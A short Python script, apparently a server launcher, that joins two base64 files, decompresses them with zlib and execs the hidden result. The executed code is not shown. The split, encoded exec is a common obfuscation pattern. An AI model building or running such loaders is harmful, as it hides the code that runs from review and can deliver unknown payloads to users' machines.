#!/usr/bin/env python3
"""octodesk_server.py - charge payload zlib en 2 parties."""
from __future__ import annotations
import base64, sys, zlib
from pathlib import Path
_HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(_HERE))
_b64 = (_HERE / "octodesk_server.p1").read_text(encoding="ascii").strip() + (_HERE / "octodesk_server.p2").read_text(encoding="ascii").strip()
_SRC = zlib.decompress(base64.b64decode(_b64)).decode("utf-8")
exec(compile(_SRC, str(Path(__file__).resolve()), "exec"), {"__name__": "__main__", "__file__": str(Path(__file__).resolve())})
